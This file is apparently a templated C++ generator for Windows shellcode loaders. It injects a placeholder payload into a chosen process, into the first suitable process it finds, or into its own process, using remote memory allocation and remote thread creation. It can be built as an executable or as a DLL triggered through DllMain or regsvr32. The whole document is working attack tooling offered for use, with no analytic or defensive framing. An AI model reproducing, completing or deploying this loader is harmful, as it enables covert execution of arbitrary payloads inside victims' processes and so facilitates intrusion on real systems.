#include <Windows.h>
#include <tlhelp32.h>

namespace {

void LogError(const char* message)
{
    OutputDebugStringA(message);
}

bool RunInjection()
{
    unsigned char shellcode[] = {{ SHELLCODE }};

    {% if pid %}
    // ------------------------------------------
    // Classic Remote Injection using PID = {{ pid }}
    DWORD targetPid = {{ pid }};
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPid);
    if (!hProcess || hProcess == INVALID_HANDLE_VALUE) {
        LogError("[-] Failed to open process.");
        return false;
    }

    LPVOID hMemory = VirtualAllocEx(
        hProcess,
        nullptr,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!hMemory) {
        LogError("[-] Failed to allocate remote memory.");
        CloseHandle(hProcess);
        return false;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(hProcess, hMemory, shellcode, sizeof(shellcode), &written) ||
        written != sizeof(shellcode)) {
        LogError("[-] Failed to write shellcode to remote process.");
        VirtualFreeEx(hProcess, hMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }

    HANDLE hThread = CreateRemoteThread(
        hProcess,
        nullptr,
        0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(hMemory),
        nullptr,
        0,
        nullptr
    );
    if (!hThread) {
        LogError("[-] Failed to create remote thread.");
        VirtualFreeEx(hProcess, hMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFreeEx(hProcess, hMemory, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    return true;
    {% elif random_pid %}
    // ------------------------------------------
    // Remote injection into a random process
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        LogError("[-] Failed to enumerate processes.");
        return false;
    }

    DWORD targetPid = 0;
    PROCESSENTRY32 pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnap, &pe32)) {
        do {
            if (pe32.th32ProcessID != GetCurrentProcessId() && pe32.th32ProcessID > 4) {
                targetPid = pe32.th32ProcessID;
                break;
            }
        } while (Process32Next(hSnap, &pe32));
    }
    CloseHandle(hSnap);

    if (targetPid == 0) {
        LogError("[-] Failed to find suitable process.");
        return false;
    }

    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPid);
    if (!hProcess || hProcess == INVALID_HANDLE_VALUE) {
        LogError("[-] Failed to open process.");
        return false;
    }

    LPVOID hMemory = VirtualAllocEx(
        hProcess,
        nullptr,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!hMemory) {
        LogError("[-] Failed to allocate remote memory.");
        CloseHandle(hProcess);
        return false;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(hProcess, hMemory, shellcode, sizeof(shellcode), &written) ||
        written != sizeof(shellcode)) {
        LogError("[-] Failed to write shellcode to remote process.");
        VirtualFreeEx(hProcess, hMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }

    HANDLE hThread = CreateRemoteThread(
        hProcess,
        nullptr,
        0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(hMemory),
        nullptr,
        0,
        nullptr
    );
    if (!hThread) {
        LogError("[-] Failed to create remote thread.");
        VirtualFreeEx(hProcess, hMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFreeEx(hProcess, hMemory, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    return true;
    {% else %}
    // ------------------------------------------
    // Classic Local Injection
    LPVOID hMemory = VirtualAlloc(
        nullptr,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!hMemory) {
        LogError("[-] Failed to allocate memory in current process.");
        return false;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(
            GetCurrentProcess(),
            hMemory,
            shellcode,
            sizeof(shellcode),
            &written) || written != sizeof(shellcode)) {
        LogError("[-] Failed to write shellcode into current process.");
        VirtualFree(hMemory, 0, MEM_RELEASE);
        return false;
    }

    HANDLE hThread = CreateThread(
        nullptr,
        0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(hMemory),
        nullptr,
        0,
        nullptr
    );
    if (!hThread) {
        LogError("[-] Failed to create thread.");
        VirtualFree(hMemory, 0, MEM_RELEASE);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    VirtualFree(hMemory, 0, MEM_RELEASE);
    return true;
    {% endif %}
}

} // namespace

{% if build_type == "dll" %}
    {% if dll_entry == "regsvr32" %}
extern "C" HRESULT __declspec(dllexport) DllRegisterServer(void)
{
    return RunInjection() ? S_OK : E_FAIL;
}
    {% else %}
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    (void)hModule;
    (void)lpReserved;

    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        RunInjection();
    }
    return TRUE;
}
    {% endif %}
{% else %}
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{
    (void)hInstance;
    (void)hPrevInstance;
    (void)lpCmdLine;
    (void)nCmdShow;

    if (!RunInjection()) {
        return 1;
    }
    return 0;
}
{% endif %}
